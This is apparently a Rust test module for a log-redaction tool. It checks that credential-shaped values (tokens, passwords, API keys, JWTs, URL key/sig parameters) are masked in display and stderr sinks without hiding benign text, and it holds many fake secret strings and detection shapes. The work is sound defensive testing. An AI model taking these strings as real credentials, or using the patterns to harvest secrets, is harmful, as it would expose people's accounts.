        for s in [
            "token=Z",
            "secret=hunter2",
            "pwd=abc",
            "api_key=abc123",
            "apikey=abc",
            "password=a",
            "x token=Z  # keep",
            "curl \"https://h/p?a=1&token=abc123&b=2\"",
            "?left=ok&token=Z&right=ok",
            "export TOKEN=abc",
            "TOKEN=abc cmd",
            "token=\"ab\"",
            "TOKEN=\"ab cd\"",
            "{\"secret\":\"s3\"}",
            "secret: s3",
            "token: reached",
            "secret: \"s3\"",
            "token = abc",
            "A=1\nTOKEN=Z\nB=2",
            "token=abc\ndef",
            "password=\"abc\n  def\" tail",
            "token_count=5",
            "api_key_env=OPENAI_KEY",
            "tokens=Z",
            "token_limit=Z",
            "tokenizer=x",
            "max_token=Z",
            "response=client.send(x)",
            "retry=1",
            "password=$HOME",
            "password=${X}",
            "token=ab$cd",
            "password==",
            "password=",
            "password=%s",
            "token=[REDACTED:github-token]",
            "x token=password='hunter2;x' tail",
            "x secret=token=secret=password='SECRETVALUE12' tail",
            "password:\n  correct: horse\nafter: 1",
            "password: |\n  a\n  b\nnext: 1",
        ] {
            v.push(s.to_string());
        }
        let parts = [
            "token=",
            "TOKEN=",
            "secret=",
            "pwd=",
            "api_key=",
            "apikey=",
            "api-key=",
            "db_password=",
            "x_signature=",
            "passphrase=",
            "client_secret=",
            "build_token=",
            "token_count=",
            "tokens=",
            "retry=",
            "password=",
            "\"token\":",
            "secret: ",
            "\"secret\": ",
            "token: ",
            "Z",
            "abc",
            "hunter2",
            "Zq8Zq8Zq8Zq8Zq8Zq8Zq8",
            "$X",
            "%s",
            "%2F",
            "a(b)",
            "\"",
            "'",
            " ",
            "&",
            "?",
            ";",
            "\n",
            "\r\n",
            "\\n",
            "\t",
            "# keep",
            "[REDACTED:x]",
            "Authorization: ",
            "Bearer ",
            "=",
            ",",
            "{",
            "}",
            "\u{b}",
            "export ",
            "ghp_J9kQJ9kQJ9kQJ9kQJ9kQJ9kQ",
            "x-api-key: ",
            "Basic ",
            "Authorization: Digest username=\"u\", response=\"",
            "postgres://u:p@h/db",
            "sk-ant-FAKEFAKEFAKEFAKEFAKEFAKE",
            "password: |\n  ",
            "token: >-\n  ",
            "\"}",
        ];
        let mut state = 44_u64;
        let mut next = move |n: usize| {
            state = state
                .wrapping_mul(6_364_136_223_846_793_005)
                .wrapping_add(1_442_695_040_888_963_407);
            ((state >> 33) % n as u64) as usize
        };
        for _ in 0..300 {
            v.push((0..1 + next(8)).map(|_| parts[next(parts.len())]).collect());
        }
        v
    }

    /// The whole golden table under `Only::Main` (pattern sink, one-line sink).
    fn a44_golden_table() -> String {
        let mut out = String::new();
        for input in a44_golden_inputs() {
            let pat = only_rules(Only::Main, || pattern_scrub(&input));
            let one = main_one_line(&input);
            out.push_str(&format!(
                "{}\t{}\t{}\n",
                a44_esc(&input),
                a44_esc(&pat),
                a44_esc(&one)
            ));
        }
        out
    }

    /// `Rules::Main` is byte-for-byte what it was: the golden table was written from origin/main
    /// 8a03dde7 (`CHELA_UPDATE_GOLDEN=1` rewrites it; never on a branch that changes Main).
    #[test]
    fn a44_main_rules_unchanged() {
        let path = concat!(env!("CARGO_MANIFEST_DIR"), "/tests/golden/scrub_main.tsv");
        let table = a44_golden_table();
        if std::env::var_os("CHELA_UPDATE_GOLDEN").is_some_and(|v| v == "1") {
            std::fs::write(path, &table).expect("write golden");
        }
        let golden = std::fs::read_to_string(path).expect("golden table");
        assert!(golden.lines().count() >= 300, "golden too small");
        for (n, (want, got)) in golden.lines().zip(table.lines()).enumerate() {
            assert_eq!(got, want, "golden row {n}");
        }
        assert_eq!(table.lines().count(), golden.lines().count());
    }

    /// One generated input: the text, and the planted value when a key in N owns it outside
    /// the exception set (it must then be hidden).
    fn a44_gen(next: &mut impl FnMut(usize) -> usize) -> (String, Option<String>) {
        const KEYS: [&str; 22] = [
            "token",
            "TOKEN",
            "secret",
            "pwd",
            "api_key",
            "apikey",
            "api-key",
            "Api_Key",
            "password",
            "passwd",
            "passphrase",
            "signature",
            "credential",
            "x_signature",
            "db_password",
            "build_token",
            "MY_TOKEN",
            "client_secret",
            "access_token",
            "oauth_token",
            "refresh_token",
            "db.secret",
        ];
        const DECOYS: [&str; 8] = [
            "token_count",
            "tokens",
            "api_key_env",
            "retry",
            "response",
            "tokenizer",
            "secret_name",
            "max_response",
        ];
        const BEFORE: [&str; 12] = [
            "",
            "x ",
            "export ",
            "?a=1&",
            "{\"cmd\":\"",
            "\n",
            "\r\n",
            "\\n",
            "[REDACTED:x] ",
            "ghp_abcdefghijklmnopqrstuvwxyz0123 ",
            "A=1\n",
            "- ",
        ];
        const AFTER: [&str; 10] = [
            "", " ", "  # keep", "&b=2", ";echo ok", "\n", "\r\nB=2", "\"}", " cmd", "\\nnext",
        ];
        // Letters no key, context or marker label holds, so the value is found only as itself.
        // `%` (review A round 2): a value holding one is still a value.
        const ALPHA: &[u8] = b"QVXJZ%";
        let len = 1 + next(40);
        // The first character is never `%`, so no value is only printf placeholders (exempt).
        let value: String = (0..len)
            .map(|k| ALPHA[next(ALPHA.len() - usize::from(k == 0))] as char)
            .collect();
        let decoy = next(5) == 0;
        let key = if decoy {
            DECOYS[next(DECOYS.len())]
        } else {
            KEYS[next(KEYS.len())]
        };
        let (form, planted) = match next(10) {
            0 => (format!("\"{key}\":\"{value}\""), true),
            1 => (format!("{key}: \"{value}\""), true),
            2 => (format!("{key}='{value}'"), true),
            3 => (format!("{key}=\"{value}\""), true),
            // Outside N's shapes: blanks around `=`, a bare YAML scalar, a reference.
            4 => (format!("{key} = {value}"), false),
            5 => (format!("{key}: {value}"), false),
            6 => (format!("{key}=${value}"), false),
            _ => (format!("{key}={value}"), true),
        };
        let mut text = String::from(BEFORE[next(BEFORE.len())]);
        text.push_str(&form);
        text.push_str(AFTER[next(AFTER.len())]);
        if next(4) == 0 {
            text.push_str(" password=QQQ tail");
        }
        // A mask shape (`XXX`, round 3) is an exemption, not a planted value.
        let shape = value.len() >= 3 && value.bytes().all(|c| c == b'X');
        (text, (planted && !decoy && !shape).then_some(value))
    }

    /// chela#44 superset gate: over generated inputs, (S) the head sinks show no byte main's
    /// rules hide, and (A) a value a key in N owns is hidden whatever its length. Seeds and
    /// runs from `CHELA_SUPERSET_SEEDS`/`CHELA_SUPERSET_RUNS` (default one seed, 2000 runs).
    #[test]
    fn a44_superset_and_fail_closed_over_generated_inputs() {
        let seeds: Vec<u64> = std::env::var("CHELA_SUPERSET_SEEDS")
            .ok()
            .map(|v| v.split(',').filter_map(|x| x.trim().parse().ok()).collect())
            .unwrap_or_else(|| vec![44]);
        let runs: usize = std::env::var("CHELA_SUPERSET_RUNS")
            .ok()
            .and_then(|v| v.parse().ok())
            .unwrap_or(2000);
        let (mut total, mut planted, mut superset_fail, mut leaks) = (0, 0, 0, 0);
        for seed in seeds {
            let mut state = seed;
            let mut next = move |n: usize| {
                state = state
                    .wrapping_mul(6_364_136_223_846_793_005)
                    .wrapping_add(1_442_695_040_888_963_407);
                ((state >> 33) % n as u64) as usize
            };
            for _ in 0..runs {
                let (text, value) = a44_gen(&mut next);
                total += 1;
                let pat = (
                    only_rules(Only::Main, || pattern_scrub(&text)),
                    pattern_scrub(&text),
                );
                let one = (main_one_line(&text), scrub_one_line(&text));
                // Round 3b: also against origin/main's full output (every rule but rule A).
                let full = (without_rule_a(|| pattern_scrub(&text)), pat.1.clone());
                let full_one = (without_rule_a(|| scrub_one_line(&text)), one.1.clone());
                for (main, head) in [&pat, &one, &full, &full_one] {
                    if !hides_what_main_hides(main, head) {
                        superset_fail += 1;
                        eprintln!("SUPERSET {text:?}: main {main:?} / head {head:?}");
                    }
                }
                if let Some(v) = value {
                    planted += 1;
                    for head in [&pat.1, &one.1] {
                        if bare(head).contains(&v) {
                            leaks += 1;
                            eprintln!("LEAK {text:?} -> {head:?}");
                        }
                    }
                }
            }
        }
        eprintln!(
            "a44 superset: {total} inputs, {planted} planted, {superset_fail} superset failures, \
             {leaks} leaks"
        );
        assert_eq!(superset_fail, 0);
        assert_eq!(leaks, 0);
        assert!(
            planted * 2 > total,
            "too few planted rows: {planted}/{total}"
        );
    }

    /// Check Rule A with many short `token=` values on one line. chela#545: count bytes
    /// recorded by the instrumented value readers across both scrub calls at 2 KiB and
    /// 16 KiB: 8x the input must cost under 16x the count. In release, also require both
    /// scrub calls together to finish in under 3 seconds on 1 MiB per unit.
    #[test]
    fn a44_rule_a_scrubs_in_linear_time() {
        use std::time::Instant;
        // Round 2 (review A I1): units whose value is exempt or ends in no terminator, so a
        // scan that does not advance past an exempt value would re-read the run per match.
        for unit in [
            // Round 3b (review B I1): an unclosed group holding a blank, repeated on one line.
            "token=$(a ",
            "token=f(a ",
            "token=${a ",
            "token=(a ",
            "token=$( ",
            "password=$(é ",
            "token=$(é\n",
            "token=`a ",
            "x token=f(a ",
            "token=f(\"a\" ",
            "token=$(\"x\" ",
            "x token=f(a token=f(b ",
            "token=Z ",
            "x_secret=\"Q\" ",
            "pwd=a$b&",
            "\"token\":\"Z\",",
            "token=%/",
            "token=%-",
            "x_token=%.",
            "pwd=%!",
            "token=$X",
            "token=%s ",
            "token=client.send(",
            "token=ab\"c\"",
            // Round 3: groups left open, nested calls, `$` forms, an escaped opener.
            "token=$(",
            "token=(a",
            "token=`",
            "token=${",
            "token=f(g(",
            "token=$(a) ",
            "token=\\\"é\"",
        ] {
            let read = |n: usize| {
                let text = unit.repeat(n / unit.len());
                VALUE_READ.set(0);
                let _ = pattern_scrub(&text);
                let _ = scrub_one_line(&text);
                VALUE_READ.get()
            };
            let (small, big) = (read(2 << 10), read(16 << 10));
            // At least a byte for each unit: the readers ran and are counted.
            assert!(small >= (2 << 10) / unit.len(), "{unit:?}: {small}");
            assert!(
                big < small * 16,
                "{unit:?}: {big} bytes read at 16 KiB against {small} at 2 KiB"
            );
            // The 1 MiB ceiling is a release-gate check (debug is 10-100x slower).
            if !cfg!(debug_assertions) {
                let text = unit.repeat((1 << 20) / unit.len());
                let t0 = Instant::now();
                let _ = pattern_scrub(&text);
                let _ = scrub_one_line(&text);
                assert!(
                    t0.elapsed() < Duration::from_secs(3),
                    "{unit:?} 1 MiB: {:?}",
                    t0.elapsed()
                );
            }
        }
    }

    const HEAD_400: &str = "codex returned 400 Bad Request: ";

    fn message_line(line: &str) -> Option<String> {
        error_message_line(line, &|text| text.to_string())
    }

    /// chela#464: the body of a provider error line is replaced by its message; the words
    /// before and after the body stay; any other line is left to the caller.
    #[test]
    fn error_message_line_shows_the_message_of_a_json_body() {
        for (body, message) in [
            (r#"{"error":{"message":"m one"}}"#, "m one"),
            (r#"{"detail":"d"}"#, "d"),
            (r#"{"message":"top"}"#, "top"),
            // The first one that is not blank, in the order error.message, detail, message.
            (
                r#"{"error":{"message":"   "},"detail":"d2","message":"m2"}"#,
                "d2",
            ),
            (r#"{"error":{"message":"m1"},"detail":"d1"}"#, "m1"),
            (r#"{"error":{"message":7},"message":"m3"}"#, "m3"),
            (r#"{"message":"  padded  ","x":1}"#, "padded"),
            (r#"{"detail":"ข้อความ 🙀 ไทย"}"#, "ข้อความ 🙀 ไทย"),
        ] {
            let line = format!("{HEAD_400}{body}");
            assert_eq!(
                message_line(&line),
                Some(format!("{HEAD_400}{message}")),
                "{body}"
            );
            // What stands before the label and after the body is kept.
            let around = format!("retries exhausted: {line} (retryable — re-send)");
            assert_eq!(
                message_line(&around),
                Some(format!(
                    "retries exhausted: {HEAD_400}{message} (retryable — re-send)"
                )),
                "{body}"
            );
        }
        for line in [
            format!("{HEAD_400}plain text, not JSON"),
            HEAD_400.to_string(),
            format!(r#"{HEAD_400}{{"error":"a string"}}"#),
            format!(r#"{HEAD_400}{{"error":{{"code":"x"}}}}"#),
            format!(r#"{HEAD_400}{{"detail":[{{"msg":"a list"}}]}}"#),
            format!(r#"{HEAD_400}{{"error":{{"message":""}}}}"#),
            format!(r#"{HEAD_400}["message"]"#),
            format!(r#"{HEAD_400}{{"error":{{"message":"m"}}"#),
            // Not a provider error line: no label, or the body is not where the line says.
            r#"tool failed: {"message":"m"}"#.to_string(),
            r#"{"message":"m"} codex returned 400 Bad Request"#.to_string(),
            r#"tool said: {"message":"m"} before codex returned 400 Bad Request"#.to_string(),
        ] {
            assert_eq!(message_line(&line), None, "{line}");
        }
    }

    /// chela#464: a message is shown only when it stands in the line character for
    /// character. One spelled with JSON escapes would put characters on the line that the
    /// redactor never saw (a key, a zero-width joiner, a line break), so the line stays.
    #[test]
    fn error_message_line_leaves_a_message_spelled_with_escapes() {
        for message in [
            r"\u0073\u006b-ant-api03-AbCdEfGhIjKlMnOpQrStUv",
            r"sk-ant\u002dapi03-AbCdEfGhIjKlMnOpQrStUv",
            r"zero\u200dwidth \u200c",
            r"line\nbreak",
            r"tab\tbed",
            r#"a \"quoted\" word"#,
            r"back\\slash",
            r"sol\/idus",
            r"\ud83d\ude40",
            r"esc \u001b[2J",
        ] {
            for body in [
                format!(r#"{{"error":{{"message":"{message}"}}}}"#),
                format!(r#"{{"detail":"{message}"}}"#),
                // The first field decides; a later plain one does not stand in for it.
                format!(r#"{{"detail":"{message}","message":"plain"}}"#),
            ] {
                assert!(serde_json::from_str::<serde_json::Value>(&body).is_ok());
                assert_eq!(message_line(&format!("{HEAD_400}{body}")), None, "{body}");
            }
        }
        // The decoded words standing somewhere else in the body are not the message's own
        // spelling: the whole string token must be there, quotes included.
        let body = r#"{"detail":"\u0061b cd","note":"xab cdy"}"#;
        assert_eq!(message_line(&format!("{HEAD_400}{body}")), None);
    }

    /// chela#464: a long message is cut at 300 characters (not bytes), with `…` and no space
    /// before it; exactly 300 fit whole.
    #[test]
    fn error_message_line_cuts_a_long_message_at_300_characters() {
        let shown = |message: &str| {
            let body = serde_json::json!({"error": {"message": message}}).to_string();
            let line = message_line(&format!("{HEAD_400}{body} tail")).expect("shortened");
            let rest = line.strip_prefix(HEAD_400).expect("head").to_string();
            rest.strip_suffix(" tail").expect("tail").to_string()
        };
        let cut = shown(&"word ".repeat(400));
        assert_eq!(cut, format!("{}word…", "word ".repeat(59)));
        assert_eq!(cut.chars().count(), 300);
        let exact = format!("{}z", "word ".repeat(59) + "wor ");
        assert_eq!(exact.chars().count(), 300);
        assert_eq!(shown(&exact), exact);
        assert_eq!(shown(&format!("{exact} more")), format!("{exact}…"));
        assert_eq!(
            shown(&"คำ ".repeat(200)),
            format!("{}…", "คำ ".repeat(99) + "คำ")
        );
        assert_eq!(shown(&"é".repeat(2000)), format!("{}…", "é".repeat(300)));
    }

    /// chela#464: the order is redact, scrub, read the message, cut, redact, scrub. The
    /// message comes out of the scrubbed line (a key in it is already a marker, wherever the
    /// cut falls), and the shortened line is redacted again: a value that only exists once
    /// the rest of the body is gone is masked too.
    #[test]
    fn error_message_line_reads_the_scrubbed_line_and_redacts_the_short_one() {
        const KEY: &str = "sk-ant-api03-AbCdEfGhIjKlMnOpQrStUv";
        for lead in 240..=310 {
            let message = format!("{} {KEY} tail", "a".repeat(lead));
            let body = serde_json::json!({"detail": message}).to_string();
            let line = message_line(&format!("{HEAD_400}{body}")).expect("shortened");
            assert!(
                !line.contains("sk-ant") && !line.contains("AbCd"),
                "{lead}: {line}"
            );
            assert!(
                line.chars().count() <= HEAD_400.len() + 301,
                "{lead}: {line}"
            );
        }
        // The second redaction sees the short line: `calls` holds what it was given.
        let calls = std::cell::RefCell::new(Vec::new());
        let redact = |text: &str| {
            calls.borrow_mut().push(text.to_string());
            text.replace("Request: joined value", "Request: [REDACTED:JOINED]")
        };
        let line = format!(r#"{HEAD_400}{{"message":"joined value","k":"other"}} after"#);
        assert_eq!(
            error_message_line(&line, &redact).as_deref(),
            Some("codex returned 400 Bad Request: [REDACTED:JOINED] after")
        );
        assert_eq!(
            *calls.borrow(),
            ["codex returned 400 Bad Request: joined value after"]
        );
        // And the scrub runs on what `redact` returns.
        let leaky = |_: &str| format!("x {KEY} y");
        assert_eq!(
            error_message_line(&line, &leaky).as_deref(),
            Some("x [REDACTED:api-key] y")
        );
        // A message that is all marker stays a marker; the body's other fields are gone.
        let body = format!(r#"{{"error":{{"message":"{KEY}","param":"{KEY}"}}}}"#);
        assert_eq!(
            message_line(&format!("{HEAD_400}{body}")).as_deref(),
            Some("codex returned 400 Bad Request: [REDACTED:api-key]")
        );
    }

    // ---- sweep 2026-12-25 PR B (chela#541, #512, #485, #440): key shapes and exclusions -----

    /// Every text sink: the display/stderr pattern pass and the one-line stderr sink.
    fn p36_sinks(text: &str) -> [String; 2] {
        [pattern_scrub(text), scrub_one_line(text)]
    }

    fn p36_goes(text: &str, secret: &str, label: &str) {
        for out in p36_sinks(text) {
            assert!(!out.contains(secret), "{text:?} -> {out:?}");
            assert!(
                out.contains(&format!("[REDACTED:{label}]")),
                "{text:?} -> {out:?}"
            );
        }
    }

    fn p36_stays(text: &str) {
        for out in p36_sinks(text) {
            assert_eq!(out, text);
        }
    }

    /// chela#541-12: a Google API key, alone, glued to a word, or as a value, in every sink;
    /// the model-path subset masks it too when it stands alone.
    #[test]
    fn p36_google_api_key_is_masked_in_every_sink() {
        let key = format!("AIza{}", &"Sy0b-C_d9".repeat(4)[..35]);
        for text in [
            format!("key {key} end"),
            format!("x={key}"),
            format!("w{key}"),
            format!(r#"{{"k":"{key}"}}"#),
        ] {
            p36_goes(&text, &key[4..], "google-api-key");
        }
        assert_eq!(
            credential_scrub(&format!("v = {key}\n")),
            "v = [REDACTED:google-api-key]\n"
        );
        // A main mask inside the key (`sk-…`) does not leave its head on the stderr line: main's
        // marker stays and the new one covers the rest.
        let inner = format!("AIzaNa{}", "sk-F6emXDgkXZ8Nddb6v9k6wQ9dxXsZ6N");
        assert_eq!(
            scrub_one_line(&inner),
            "[REDACTED:google-api-key][REDACTED:api-key]"
        );
        // One character short is not the shape.
        p36_stays(&format!("x {}", &key[..38]));
    }

    /// chela#512-6: a JWT glued to a word character (`tokeneyJ…`, `x_eyJ…`) is masked; the
    /// word before it stays.
    #[test]
    fn p36_glued_jwt_is_masked() {
        let jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcDEF123_-x";
        for pre in ["token", "x_", "id9", "Bearer:"] {
            let text = format!("{pre}{jwt} ok");
            for out in p36_sinks(&text) {
                assert_eq!(out, format!("{pre}[REDACTED:jwt] ok"), "{text:?}");
            }
        }
        p36_stays("keyJson eyJ.eyJ.x eyJhbGci only");
    }

    /// chela#485-c1.4: a `key` or `sig` URL query parameter is masked as `api_key` is.
    #[test]
    fn p36_url_key_and_sig_query_params_are_masked() {
        for (text, secret) in [
            ("https://maps.example/api?key=Zq7abc&x=1", "Zq7abc"),
            ("https://h/a?foo=1&key=Zq7abc", "Zq7abc"),
            (
                "https://h/a?se=2025&sig=abcdEFGH1234%2Bxyz%3D&sp=r",
                "abcdEFGH1234",
            ),
            ("https://h/a?SIG=Zq7abc", "Zq7abc"),
            ("<a href=\"/p?a=1&amp;key=Zq7abc\">", "Zq7abc"),
        ] {
            p36_goes(text, secret, "auth-param");
        }
        // The value ends at the next parameter.
        assert_eq!(
            pattern_scrub("/a?key=Zq7abc&x=1"),
            "/a?key=[REDACTED:auth-param]&x=1"
        );
        // Not a query parameter, or not the name: unchanged.
        p36_stays("key=value sig=abc /a?monkey=Zq7 /a?keys=Zq7 /a?sigma=Zq7 /a?key_id=Zq7");
    }

    /// chela#440-c2.2: a short value right after an SGR colour code (the raw escape, the
    /// caret form, or what a sanitizer leaves of it) is masked like any other.
    #[test]
    fn p36_short_value_after_an_ansi_colour_code_is_masked() {
        for text in [
            "\x1b[31mtoken=Zq7\x1b[0m done",
            "\x1b[1mpassword=Zq7 done",
            "\x1b[1;32mapi_key=Zq7 done",
            "^[[31mtoken=Zq7 done",
            "[31msecret=Zq7 done",
            "\x1b[2Ktoken=Zq7 done",
            "\x1b[Kpwd=Zq7 done",
        ] {
            p36_goes(text, "Zq7", "auth-param");
        }
    }

    /// chela#440-c2.3: the benign shapes rule A used to mask stay readable; the same keys with a
    /// real value are still masked.
    #[test]
    fn p36_benign_shapes_are_not_masked() {
        for text in [
            r"PWD=C:\Users\bob ls",
            "PWD=C:/Users/bob ls",
            "PWD=. ls",
            "OLDPWD=../up ls",
            "token=None",
            "token=nil x=undefined",
            "token=undefined",
            "api_key=YOUR_API_KEY",
            "token=your-token-here api_key=YOUR_KEY",
            "password = input('Password: ') then more words",
            "x = getpass('Enter token: '), more",
            "x = getpass(\"Enter token: \") ok",
        ] {
            p36_stays(text);
        }
        for (text, secret) in [
            ("Uid=sa;PWD=x1y2;", "x1y2"),
            ("pwd=hunter2 ls", "hunter2"),
            ("PWD=.secret ls", ".secret"),
            ("PWD=C:hunter2 ls", "hunter2"),
            ("token=None1", "None1"),
            ("api_key=YOUR_KEY_2", "YOUR_KEY_2"),
            ("password: 'Zq7' then", "Zq7"),
            ("password: 'Zq7", "Zq7"),
            // A `)` after the quote, but the quote closes on the line: a value.
            ("password: '),x1y2' then", "x1y2"),
        ] {
            p36_goes(text, secret, "auth-param");
        }
    }

    /// The JSON-escaped tab (`\t` as text) is a word boundary, as a real tab is: the header or
    /// key after it is read, even after an earlier header on the same line.
    #[test]
    fn p36_escaped_tab_is_a_boundary() {
        let k = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
        p36_goes(&format!(r"a=1\taws_secret_access_key={k}"), k, "aws-secret");
        p36_goes(r"foo\tx-api-key: dyxTEU.erbxzxW ", "dyxTEU", "auth-header");
        p36_goes(
            &format!(
                r"x-api-key: nE2dAG7RqASnPuFm aws_secret_access_key={k}\tx-api-key: dyxTEU.erbxzxW "
            ),
            "dyxTEU",
            "auth-header",
        );
        p36_goes(r"ok\ttoken 4PEVhSG4GFK6s8FDcjzKXpJS", "4PEVhSG4", "auth");
    }

    /// The new shapes and exclusions keep both text sinks linear (chela#164 shared budget).
    #[test]
    fn p36_new_shapes_scrub_in_linear_time() {
        use std::time::Instant;
        let units = [
            "AIzaSy0b-C_d9Sy0b-C_d9Sy0b-C_d9Sy0b-C_d ",
            "AIza",
            "xeyJabcdefghij.eyJabcdefghij.x ",
            "eyJabcdefghij.",
            "/a?key=Zq7&sig=Zq7",
            "\x1b[31mtoken=Zq7 ",
            "[31m",
            r"\tx-api-key: v ",
            r"\t",
            "input('Password: ') ",
            "password: ')",
            "PWD=C:\\ pwd=. ",
        ];
        let mut slow = Vec::new();
        for unit in units {
            for (name, sink) in [
                ("pattern_scrub", pattern_scrub as fn(&str) -> String),
                ("scrub_one_line", scrub_one_line),
            ] {
                let time = |bytes: usize| {
                    let text = unit.repeat(bytes / unit.len());
                    let start = Instant::now();
                    let _ = sink(&text);
                    start.elapsed()
                };
                if let Err(fail) = scales_linearly(time, 32 * 1024, 128 * 1024, 10) {
                    slow.push((unit, name, fail));
                    break;
                }
            }
        }
        assert_eq!(slow, Vec::new());
    }

    // ---- PR #554 fix round 2 (r554a I1, M1, M2) ----------------------------------------------

    /// r554a I1: the working-directory exemption is exact-case `PWD`/`OLDPWD`, assigned with `=`
    /// in shell position, with a path-shaped value. Every other `pwd` spelling or place is a
    /// password, as on main, and a base64 value is never a path.
    #[test]
    fn p36r2_pwd_exemption_is_exact_shell_and_path_shaped() {
        for (text, secret) in [
            (
                "Server=db;Database=app;Uid=sa;Pwd=/xK9mQ2zL7vN5pR8tY1w==;",
                "xK9mQ2zL7vN5",
            ),
            (
                "Server=db;Uid=sa;pwd=/xK9mQ2zL7vN5pR8tY1w==;",
                "xK9mQ2zL7vN5",
            ),
            (
                r#"{"user":"sa","pwd":"/xK9mQ2zL7vN5pR8tY1w=="}"#,
                "xK9mQ2zL7vN5",
            ),
            (
                r#"{"user":"sa","Pwd":"~xK9mQ2zL7vN5pR8tY1w"}"#,
                "xK9mQ2zL7vN5",
            ),
            ("pwd: '/xK9mQ2zL7vN5pR8tY1w=='", "xK9mQ2zL7vN5"),
            ("pwd=/Zq7vK9mP2xT extra", "Zq7vK9mP2xT"),
            ("pwd=./Zq7vK9mP2xT", "Zq7vK9mP2xT"),
            ("pwd=$HOMEZq7vK9mP2xT", "Zq7vK9mP2xT"),
            ("PWD=$HOMEZq7vK9mP2xT", "Zq7vK9mP2xT"),
            ("pwd=${HOME}Zq7vK9mP2xT", "Zq7vK9mP2xT"),
            ("PWD=~Zq7vK9mP2xT", "Zq7vK9mP2xT"),
            ("pwd=C:/Zq7vK9mP2xT", "Zq7vK9mP2xT"),
            // Exact case, but a base64 value, or not in shell position (ODBC), or `:`.
            ("PWD=/xK9mQ2zL7vN5pR8tY1w==", "xK9mQ2zL7vN5"),
            ("Uid=sa;PWD=/home/x;", "/home/x"),
            (r#"{"PWD":"/home/x"}"#, "/home/x"),
            (r#"PWD: "/srv/app""#, "/srv/app"),
            // r554b I1: an ODBC `Pwd=` that starts with `/`.
            ("Uid=sa;Pwd=/Tr0ub4dor&3;", "Tr0ub4dor"),
        ] {
            p36_goes(text, secret, "auth-param");
        }
        // A secret after an exempt-looking value joined by a zero-width space stays hidden.
        let line = scrub_one_line("pwd=/home/x\u{200b}secret=SJxNMp;");
        assert!(!line.contains("SJxNMp"), "{line:?}");
        for text in [
            "PWD=/Users/x/proj",
            "PWD=$HOME/proj",
            "OLDPWD=~/x",
            "export OLDPWD=/tmp/y",
            // `OLDPWD` is not a credential key at all (rule A needs a separator before `pwd`).
            "OLDPWD=/xK9+mQ2zL7vN5pR8 oldpwd=/tmp/y",
            "env PWD=/srv/app OLDPWD=..",
            r"PWD=C:\Users\bob",
            r#"declare -x PWD="/home/u""#,
            r"a\nPWD=/srv/app",
        ] {
            p36_stays(text);
        }
    }

    /// r554a M1: only a call's string argument (`input('Password: ')`) closes before the value;
    /// an unclosed quoted value that starts with a closer, cut at the line end, is masked as on
    /// main.
    #[test]
    fn p36r2_unclosed_value_starting_with_a_closer_is_masked() {
        for text in [
            r#""password": ")Zq7vK9mP2xT"#,
            r#"password: ")Zq7vK9mP2xT # comment"#,
            r#""password": ")Zq7vK9mP2xT and more words after it"#,
            r#""password": ")Zq7vK9mP2xT\"#,
            r#""token": ",Zq7vK9mP2xT"#,
            r#""api_key": ";Zq7vK9mP2xT"#,
            r#""secret": "}Zq7vK9mP2xT"#,
            r#""secret": "]Zq7vK9mP2xT"#,
            "password: ')Zq7vK9mP2xT",
            r#"\"password\": \"]Zq7vK9mP2xT"#,
            r#"\"password\": \")Zq7vK9mP2xT"#,
            // A `)` after the quote, but no `(` opened the string the key sits in.
            "x 'token: ')Zq7vK9mP2xT",
            "x (y) 'token: ')Zq7vK9mP2xT",
            "f(\npassword: ')Zq7vK9mP2xT",
            // Only `)` closes a call's argument; an escaped quote is not the call's own.
            "fn('token: ']Zq7vK9mP2xT",
            r"f(\'token: \')Zq7vK9mP2xT",
        ] {
            p36_goes(text, "Zq7vK9mP2xT", "auth-param");
        }
        // A call's closing quote with a later string on the line: that string's own key reads
        // its value (main hid it only by masking on to the line end).
        p36_goes(
            r#"x = getpass("Enter token: ") ok, secret: "Zq7vK9mP2xT""#,
            "Zq7vK9mP2xT",
            "auth-param",
        );
        let text = r#"x = getpass("Enter token: ") ok, secret: "Zq7vK9mP2xT""#;
        assert!(pattern_scrub(text).starts_with(r#"x = getpass("Enter token: ") ok, secret: ""#));
    }

    /// r554a M2: the reviewer's surviving mutants, each pinned.
    #[test]
    fn p36r2_reviewer_mutants_are_pinned() {
        // A private-mode CSI (`\x1b[?25l`, the spinner's cursor hide) is a boundary.
        p36_goes("\x1b[?25ltoken=Zq7 done", "Zq7", "auth-param");
        p36_goes("[?25lpassword=Zq7 done", "Zq7", "auth-param");
        // A Google key longer than 39 characters is masked to its end, in every sink.
        let long = format!("AIza{}", "Sy0b-C_d9Q".repeat(5));
        let text = format!("k {long} end");
        for out in p36_sinks(&text)
            .into_iter()
            .chain([credential_scrub(&text)])
        {
            assert_eq!(out, "k [REDACTED:google-api-key] end", "{text:?}");
        }
        // r554b X2 and L2: a bare `your_` is not a named placeholder, and a password-type key
        // never takes the placeholder exemption.
        p36_goes("api_key=your_ ok", "your_", "auth-param");
        p36_goes(
            "passphrase=YOUR_horse_battery_staple ok",
            "horse",
            "auth-param",
        );
        // r554b X5: on the stderr line a merged origin range keeps its first span's label (the
        // block rule's), not a later one's.
        let key = format!("AIza{}", &"Sy0b-C_d9Q".repeat(4)[..35]);
        assert_eq!(
            scrub_one_line(&format!("secret:\n  {key} tail")),
            "secret:   [REDACTED:auth-param]"
        );
    }

    /// r554b M1: the encoded spellings of a `key`/`sig` query parameter (percent-encoded `?`,
    /// `&` and `=`, JSON's `\u0026`, a `;` or `#` join) are masked like `?key=`.
    #[test]
    fn p36r2_encoded_query_params_are_masked() {
        for text in [
            "/p%3Fkey%3DZq7vK9mP2xT end",
            "/p?a=1%26key%3DZq7vK9mP2xT%26x%3D1",
            "/p%3fsig%3dZq7vK9mP2xT",
            r#"{"u":"/p?a=1\u0026key=Zq7vK9mP2xT"}"#,
            r#"{"u":"/p?a=1\u0026sig=Zq7vK9mP2xT"}"#,
            "/p;key=Zq7vK9mP2xT",
            "/p#sig=Zq7vK9mP2xT",
        ] {
            p36_goes(text, "Zq7vK9mP2xT", "auth-param");
        }
        p36_stays("/p%3Fmonkey%3DZq7 /p%26keys%3DZq7 \\u0026sigma=Zq7 #keyring");
    }

    /// r554b M1: a bare YAML `passphrase:` value is masked to its plain scalar's end; null and
    /// an empty value stay.
    #[test]
    fn p36r2_bare_yaml_passphrase_is_masked() {
        for (text, secret) in [
            (
                "a passphrase: correct horse battery # c",
                "correct horse battery",
            ),
            (
                "password = input('Password: '), passphrase: KlHu6yH6404dpyGxm ok",
                "KlHu6yH6404dpyGxm",
            ),
            ("gpg_passphrase: Zq7", "Zq7"),
        ] {
